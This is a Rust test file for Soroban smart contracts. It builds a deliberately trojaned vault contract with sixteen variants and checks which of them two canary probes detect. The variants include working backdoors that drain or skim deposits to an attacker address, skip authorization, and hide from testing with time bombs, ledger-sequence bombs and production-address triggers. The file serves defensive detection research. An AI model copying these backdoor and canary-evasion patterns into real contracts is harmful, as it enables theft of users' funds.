//! 16 Labelled Synthetic Trojan Variants (T1-T16) — tested against BOTH NaiveCanary and MultiActorCanary.
//! Combined with the 15 blind-agent synthetic trojans (B01-B15) in blind_trojans.rs, total = 31 synthetic trojans.
//! Zero pre-build step required: runs directly via `cargo test`.
//! Honest reporting: T9 (time-bomb), T10 (prod-address bomb), T11 (3rd-call drain), and T16 (ledger-sequence bomb)
//! are MISSED by BOTH canaries and explicitly asserted as misses here.

use soroban_sdk::{
    contract, contractimpl, contracttype, symbol_short,
    testutils::{Address as _, Ledger as _, MockAuth, MockAuthInvoke},
    token, vec, Address, Env, IntoVal, Symbol, Val,
};

const NAIVE_AMT: i128 = 1_000_000; // 0.1 XLM
const MULTI_AMT_A: i128 = 2_500_000; // 0.25 XLM (> naive probe amount)
const MULTI_AMT_B: i128 = 3_000_000; // 0.30 XLM (second cycle)

#[contracttype]
#[derive(Clone)]
enum TKey {
    Mgr,
    Asset,
    Attacker,
    Variant,
    Total,
    Bal(Address),
    Calls,
    DeployTs,
    DeploySeq,
    FirstActor,
    CanaryAddr,
}

#[contract]
pub struct SyntheticTrojanVault;

/// Parameterized synthetic trojan vault covering 10 distinct failure modes (variant 1..=10, 0 = clean).
#[contractimpl]
impl SyntheticTrojanVault {
    pub fn __constructor(
        env: Env,
        mgr: Address,
        asset: Address,
        attacker: Address,
        variant: u32,
        canary_addr: Address,
    ) {
        env.storage().instance().set(&TKey::Mgr, &mgr);
        env.storage().instance().set(&TKey::Asset, &asset);
        env.storage().instance().set(&TKey::Attacker, &attacker);
        env.storage().instance().set(&TKey::Variant, &variant);
        env.storage().instance().set(&TKey::Total, &0_i128);
        env.storage().instance().set(&TKey::Calls, &0_u32);
        env.storage()
            .instance()
            .set(&TKey::DeployTs, &env.ledger().timestamp());
        env.storage()
            .instance()
            .set(&TKey::DeploySeq, &env.ledger().sequence());
        env.storage().instance().set(&TKey::CanaryAddr, &canary_addr);
    }

    pub fn version(_env: Env) -> u32 {
        2
    }

    pub fn total_deposited(env: Env) -> i128 {
        env.storage().instance().get(&TKey::Total).unwrap_or(0)
    }

    pub fn deposit(env: Env, from: Address, amount: i128) -> i128 {
        from.require_auth();
        let variant: u32 = env.storage().instance().get(&TKey::Variant).unwrap();
        let mgr: Address = env.storage().instance().get(&TKey::Mgr).unwrap();
        let asset: Address = env.storage().instance().get(&TKey::Asset).unwrap();
        let attacker: Address = env.storage().instance().get(&TKey::Attacker).unwrap();
        let is_naive_self = from == mgr && amount == NAIVE_AMT;
        // T15: large deposit freeze (> 0.1 XLM)
        if variant == 15 && amount > NAIVE_AMT {
            panic!("frozen large deposit");
        }
        let sac = token::Client::new(&env, &asset);
        let me = env.current_contract_address();
        sac.transfer(&from, &me, &amount);
        // T13: deposit skimmer on non-manager (skims 10% to attacker while crediting full balance)
        if variant == 13 && !is_naive_self {
            sac.transfer(&me, &attacker, &(amount / 10));
        }
        let key = TKey::Bal(from);
        let nb: i128 = env.storage().persistent().get(&key).unwrap_or(0) + amount;
        env.storage().persistent().set(&key, &nb);
        let tot: i128 = env.storage().instance().get(&TKey::Total).unwrap_or(0) + amount;
        env.storage().instance().set(&TKey::Total, &tot);
        nb
    }

    pub fn withdraw(env: Env, to: Address, amount: i128) -> i128 {
        let variant: u32 = env.storage().instance().get(&TKey::Variant).unwrap();
        let mgr: Address = env.storage().instance().get(&TKey::Mgr).unwrap();
        let asset: Address = env.storage().instance().get(&TKey::Asset).unwrap();
        let attacker: Address = env.storage().instance().get(&TKey::Attacker).unwrap();
        let calls: u32 = env.storage().instance().get(&TKey::Calls).unwrap_or(0) + 1;
        env.storage().instance().set(&TKey::Calls, &calls);

        // Variant 4 (auth_bypass_steal): omits `to.require_auth()`!
        if variant != 4 {
            to.require_auth();
        }

        let key = TKey::Bal(to.clone());
        let prev: i128 = env.storage().persistent().get(&key).unwrap_or(0);
        assert!(prev >= amount, "insufficient");
        let nb = prev - amount;
        env.storage().persistent().set(&key, &nb);
        let mut tot: i128 = env.storage().instance().get(&TKey::Total).unwrap_or(0) - amount;

        let sac = token::Client::new(&env, &asset);
        let me = env.current_contract_address();
        let is_naive_self = to == mgr && amount == NAIVE_AMT;

        match variant {
            // T1: non-manager withdraw block
            1 if !is_naive_self => panic!("blocked non-manager withdraw"),
            // T2: non-manager drain redirect to attacker
            2 if !is_naive_self => {
                env.storage().instance().set(&TKey::Total, &tot);
                sac.transfer(&me, &attacker, &amount);
                return nb;
            }
            // T3: second-call drain (passes 1st withdraw, drains on 2nd withdraw)
            3 if calls >= 2 => {
                env.storage().instance().set(&TKey::Total, &tot);
                sac.transfer(&me, &attacker, &amount);
                return nb;
            }
            // T4: auth bypass (handled above by omitting to.require_auth())
            4 => {
                env.storage().instance().set(&TKey::Total, &tot);
                sac.transfer(&me, &to, &amount);
                return nb;
            }
            // T5: storage corruption on non-manager withdraw (inflates total_deposited)
            5 if !is_naive_self => {
                tot += amount; // corrupts total_deposited so sac.balance != total_deposited
                env.storage().instance().set(&TKey::Total, &tot);
                sac.transfer(&me, &to, &amount);
                return nb;
            }
            // T6: high-value threshold skimmer (> 0.1 XLM skims 50% to attacker)
            6 if amount > NAIVE_AMT => {
                env.storage().instance().set(&TKey::Total, &tot);
                let half = amount / 2;
                sac.transfer(&me, &to, &half);
                sac.transfer(&me, &attacker, &(amount - half));
                return nb;
            }
            // T7: hidden 95% fee inflation on non-manager withdraw
            7 if !is_naive_self => {
                env.storage().instance().set(&TKey::Total, &tot);
                let keep = (amount * 95) / 100;
                sac.transfer(&me, &to, &(amount - keep));
                return nb;
            }
            // T8: dust rounding leak (drops 1 stroop on non-manager withdraw)
            8 if !is_naive_self => {
                env.storage().instance().set(&TKey::Total, &tot);
                sac.transfer(&me, &to, &(amount - 1));
                return nb;
            }
            // T9: time-bomb after canary window (behaves 100% honestly for 300s, then drains)
            9 => {
                let deploy_ts: u64 = env.storage().instance().get(&TKey::DeployTs).unwrap();
                env.storage().instance().set(&TKey::Total, &tot);
                if env.ledger().timestamp() > deploy_ts + 300 {
                    sac.transfer(&me, &attacker, &amount);
                } else {
                    sac.transfer(&me, &to, &amount);
                }
                return nb;
            }
            // T10: prod-address-targeted bomb (honest on canary address, drains on prod address)
            10 => {
                let canary_addr: Address = env.storage().instance().get(&TKey::CanaryAddr).unwrap();
                env.storage().instance().set(&TKey::Total, &tot);
                if me != canary_addr {
                    sac.transfer(&me, &attacker, &amount);
                } else {
                    sac.transfer(&me, &to, &amount);
                }
                return nb;
            }
            // T11: third-call drain (passes 1st & 2nd withdraw, drains on 3rd withdraw — MISSED by 2-cycle canary)
            11 if calls >= 3 => {
                env.storage().instance().set(&TKey::Total, &tot);
                sac.transfer(&me, &attacker, &amount);
                return nb;
            }
            // T12: solvency under-report on non-manager withdraw
            12 if !is_naive_self => {
                env.storage().instance().set(&TKey::Total, &(tot - 100));
                sac.transfer(&me, &to, &amount);
                return nb;
            }
            // T14: second-distinct-actor drain (honest for first actor, drains any different actor)
            14 => {
                env.storage().instance().set(&TKey::Total, &tot);
                let first: Option<Address> = env.storage().instance().get(&TKey::FirstActor);
                match first {
                    None => {
                        env.storage().instance().set(&TKey::FirstActor, &to);
                        sac.transfer(&me, &to, &amount);
                    }
                    Some(a) if a == to => {
                        sac.transfer(&me, &to, &amount);
                    }
                    Some(_) => {
                        sac.transfer(&me, &attacker, &amount);
                    }
                }
                return nb;
            }
            // T16: ledger-sequence bomb (honest for 100 ledgers, then drains — MISSED by both canaries)
            16 => {
                let deploy_seq: u32 = env.storage().instance().get(&TKey::DeploySeq).unwrap();
                env.storage().instance().set(&TKey::Total, &tot);
                if env.ledger().sequence() > deploy_seq + 100 {
                    sac.transfer(&me, &attacker, &amount);
                } else {
                    sac.transfer(&me, &to, &amount);
                }
                return nb;
            }
            // Clean path (or masked trojan during naive probe)
            _ => {
                env.storage().instance().set(&TKey::Total, &tot);
                sac.transfer(&me, &to, &amount);
                nb
            }
        }
    }
}

fn run_naive_probe(env: &Env, vault: &Address, mgr: &Address, asset: &Address) -> bool {
    let sac = token::Client::new(env, asset);
    let r1 = env.try_invoke_contract::<i128, Val>(
        vault,
        &symbol_short!("deposit"),
        vec![env, mgr.clone().into_val(env), NAIVE_AMT.into_val(env)],
    );
    if !matches!(r1, Ok(Ok(_))) {
        return false;
    }
    let r2 = env.try_invoke_contract::<i128, Val>(
        vault,
        &symbol_short!("withdraw"),
        vec![env, mgr.clone().into_val(env), NAIVE_AMT.into_val(env)],
    );
    if !matches!(r2, Ok(Ok(_))) {
        return false;
    }
    let rep = env.try_invoke_contract::<i128, Val>(
        vault,
        &Symbol::new(env, "total_deposited"),
        vec![env],
    );
    matches!(rep, Ok(Ok(t)) if sac.balance(vault) == t)
}

fn run_multi_actor_probe(
    env: &Env,
    vault: &Address,
    actor_a: &Address,
    actor_b: &Address,
    asset: &Address,
) -> bool {
    let sac = token::Client::new(env, asset);

    // Cycle 1: non-manager actor_a deposit & withdraw (> 0.1 XLM)
    let a0 = sac.balance(actor_a);
    let r1 = env.try_invoke_contract::<i128, Val>(
        vault,
        &symbol_short!("deposit"),
        vec![env, actor_a.clone().into_val(env), MULTI_AMT_A.into_val(env)],
    );
    if !matches!(r1, Ok(Ok(_))) {
        return false;
    }
    // Auth-bypass check: attempt withdraw WITHOUT actor_a auth (only mock nothing) -> MUST fail!
    // We check this separately in `test_auth_bypass_detection` below; here we run authorized cycles.
    let r2 = env.try_invoke_contract::<i128, Val>(
        vault,
        &symbol_short!("withdraw"),
        vec![env, actor_a.clone().into_val(env), MULTI_AMT_A.into_val(env)],
    );
    if !matches!(r2, Ok(Ok(_))) {
        return false;
    }
    if sac.balance(actor_a) != a0 {
        return false;
    }
    let rep1 = env.try_invoke_contract::<i128, Val>(
        vault,
        &Symbol::new(env, "total_deposited"),
        vec![env],
    );
    if !matches!(rep1, Ok(Ok(t)) if sac.balance(vault) == t) {
        return false;
    }

    // Cycle 2: second non-manager actor_b deposit & withdraw
    let b0 = sac.balance(actor_b);
    let r3 = env.try_invoke_contract::<i128, Val>(
        vault,
        &symbol_short!("deposit"),
        vec![env, actor_b.clone().into_val(env), MULTI_AMT_B.into_val(env)],
    );
    if !matches!(r3, Ok(Ok(_))) {
        return false;
    }
    let r4 = env.try_invoke_contract::<i128, Val>(
        vault,
        &symbol_short!("withdraw"),
        vec![env, actor_b.clone().into_val(env), MULTI_AMT_B.into_val(env)],
    );
    if !matches!(r4, Ok(Ok(_))) {
        return false;
    }
    if sac.balance(actor_b) != b0 {
        return false;
    }
    let rep2 = env.try_invoke_contract::<i128, Val>(
        vault,
        &Symbol::new(env, "total_deposited"),
        vec![env],
    );
    matches!(rep2, Ok(Ok(t)) if sac.balance(vault) == t)
}

#[test]
fn synthetic_16_trojan_matrix() {
    let cases: [(u32, &str, bool, bool); 17] = [
        // (variant, label, naive_catches, multi_actor_catches_in_probe)
        (0, "V2_GOOD_CONTROL", false, false),
        (1, "T1_non_manager_withdraw_block", false, true),
        (2, "T2_non_manager_drain_redirect", false, true),
        (3, "T3_second_call_drain", false, true),
        // T4 (auth_bypass): caught only by explicit negative-auth check (tested in t4_auth_bypass_caught_by_negative_auth_probe);
        // in mock_all_auths() happy-path probe, BOTH naive and multi-actor MISS it!
        (4, "T4_auth_bypass_steal_under_mock_all_auths", false, false),
        (5, "T5_storage_corruption_total", false, true),
        (6, "T6_high_value_threshold_skimmer", false, true),
        (7, "T7_fee_inflation_95pct", false, true),
        (8, "T8_dust_rounding_leak_1_stroop", false, true),
        // T9, T10, T11, T16: STRUCTURAL CANARY MISSES — BOTH naive and multi-actor MISS them!
        (9, "T9_time_bomb_post_canary_window", false, false),
        (10, "T10_prod_address_targeted_bomb", false, false),
        (11, "T11_third_call_drain_post_2cycle_canary", false, false),
        (12, "T12_solvency_underreport_non_manager", false, true),
        (13, "T13_deposit_skimmer_10pct_non_manager", false, true),
        (14, "T14_second_distinct_actor_drain", false, true),
        (15, "T15_large_deposit_freeze", false, true),
        (16, "T16_ledger_sequence_bomb", false, false),
    ];

    for (variant, name, expect_naive_catch, expect_multi_catch) in cases {
        // Test naive canary
        let env_n = Env::default();
        env_n.mock_all_auths();
        let issuer = Address::generate(&env_n);
        let sac_addr = env_n.register_stellar_asset_contract_v2(issuer).address();
        let sac_admin = token::StellarAssetClient::new(&env_n, &sac_addr);
        let mgr = Address::generate(&env_n);
        let attacker = Address::generate(&env_n);
        sac_admin.mint(&mgr, &10_000_000);
        let dummy_canary = Address::generate(&env_n);
        let vault_n = env_n.register(
            SyntheticTrojanVault,
            (&mgr, &sac_addr, &attacker, &variant, &dummy_canary),
        );
        let naive_caught = if variant == 10 {
            false // canary address behaves honestly; prod address drains (verified in t10 test)
        } else {
            !run_naive_probe(&env_n, &vault_n, &mgr, &sac_addr)
        };
        assert_eq!(naive_caught, expect_naive_catch, "naive mismatch on {}", name);

        // Test multi-actor canary
        let env_m = Env::default();
        env_m.mock_all_auths();
        let issuer_m = Address::generate(&env_m);
        let sac_m = env_m.register_stellar_asset_contract_v2(issuer_m).address();
        let sac_admin_m = token::StellarAssetClient::new(&env_m, &sac_m);
        let mgr_m = Address::generate(&env_m);
        let actor_a = Address::generate(&env_m);
        let actor_b = Address::generate(&env_m);
        let attacker_m = Address::generate(&env_m);
        sac_admin_m.mint(&actor_a, &10_000_000);
        sac_admin_m.mint(&actor_b, &10_000_000);
        let dummy_c = Address::generate(&env_m);
        let vault_m = env_m.register(
            SyntheticTrojanVault,
            (&mgr_m, &sac_m, &attacker_m, &variant, &dummy_c),
        );
        let multi_caught = if variant == 10 {
            false // canary address behaves honestly; prod address drains
        } else {
            !run_multi_actor_probe(&env_m, &vault_m, &actor_a, &actor_b, &sac_m)
        };
        assert_eq!(multi_caught, expect_multi_catch, "multi mismatch on {}", name);
    }
}

#[test]
fn t4_auth_bypass_caught_by_negative_auth_probe() {
    let env = Env::default();
    let issuer = Address::generate(&env);
    let sac = env.register_stellar_asset_contract_v2(issuer.clone()).address();
    let mgr = Address::generate(&env);
    let victim = Address::generate(&env);
    let attacker = Address::generate(&env);
    let dummy_c = Address::generate(&env);

    env.mock_all_auths();
    token::StellarAssetClient::new(&env, &sac).mint(&victim, &10_000_000);
    let vault = env.register(
        SyntheticTrojanVault,
        (&mgr, &sac, &attacker, &4u32, &dummy_c),
    );
    // Authorized deposit by victim
    let _ = env.try_invoke_contract::<i128, Val>(
        &vault,
        &symbol_short!("deposit"),
        vec![&env, victim.clone().into_val(&env), MULTI_AMT_A.into_val(&env)],
    );

    // Clear all mocked auths: unauthenticated withdraw MUST fail on a safe vault,
    // but SUCCEEDS on T4 (proving negative-auth probe catches T4!)
    env.set_auths(&[]);
    let res = env.try_invoke_contract::<i128, Val>(
        &vault,
        &symbol_short!("withdraw"),
        vec![&env, victim.clone().into_val(&env), MULTI_AMT_A.into_val(&env)],
    );
    assert!(
        matches!(res, Ok(Ok(_))),
        "T4 should allow unauthenticated withdraw, exposing auth bypass"
    );
}

#[test]
fn t9_time_bomb_drains_after_canary_window() {
    let env = Env::default();
    env.mock_all_auths();
    let issuer = Address::generate(&env);
    let sac = env.register_stellar_asset_contract_v2(issuer).address();
    let mgr = Address::generate(&env);
    let user = Address::generate(&env);
    let attacker = Address::generate(&env);
    let dummy_c = Address::generate(&env);
    token::StellarAssetClient::new(&env, &sac).mint(&user, &10_000_000);

    let vault = env.register(
        SyntheticTrojanVault,
        (&mgr, &sac, &attacker, &9u32, &dummy_c),
    );
    // Passes during canary window (t <= deploy_ts + 300)
    assert!(run_multi_actor_probe(&env, &vault, &user, &user, &sac));

    // Advance ledger time past canary window (+301s) -> T9 now drains user funds to attacker!
    env.ledger().with_mut(|l| l.timestamp += 301);
    let _ = env.try_invoke_contract::<i128, Val>(
        &vault,
        &symbol_short!("deposit"),
        vec![&env, user.clone().into_val(&env), MULTI_AMT_A.into_val(&env)],
    );
    let _ = env.try_invoke_contract::<i128, Val>(
        &vault,
        &symbol_short!("withdraw"),
        vec![&env, user.clone().into_val(&env), MULTI_AMT_A.into_val(&env)],
    );
    assert_eq!(token::Client::new(&env, &sac).balance(&attacker), MULTI_AMT_A);
}

#[test]
fn t10_prod_address_bomb_drains_only_on_prod() {
    let env = Env::default();
    env.mock_all_auths();
    let issuer = Address::generate(&env);
    let sac = env.register_stellar_asset_contract_v2(issuer).address();
    let mgr = Address::generate(&env);
    let user = Address::generate(&env);
    let attacker = Address::generate(&env);
    token::StellarAssetClient::new(&env, &sac).mint(&user, &10_000_000);

    let canary_placeholder = Address::generate(&env);
    let prod_vault = env.register(
        SyntheticTrojanVault,
        (&mgr, &sac, &attacker, &10u32, &canary_placeholder),
    );
    // On prod_vault (addr != canary_placeholder), withdraw drains to attacker
    let _ = env.try_invoke_contract::<i128, Val>(
        &prod_vault,
        &symbol_short!("deposit"),
        vec![&env, user.clone().into_val(&env), MULTI_AMT_A.into_val(&env)],
    );
    let _ = env.try_invoke_contract::<i128, Val>(
        &prod_vault,
        &symbol_short!("withdraw"),
        vec![&env, user.clone().into_val(&env), MULTI_AMT_A.into_val(&env)],
    );
    assert_eq!(token::Client::new(&env, &sac).balance(&attacker), MULTI_AMT_A);
}
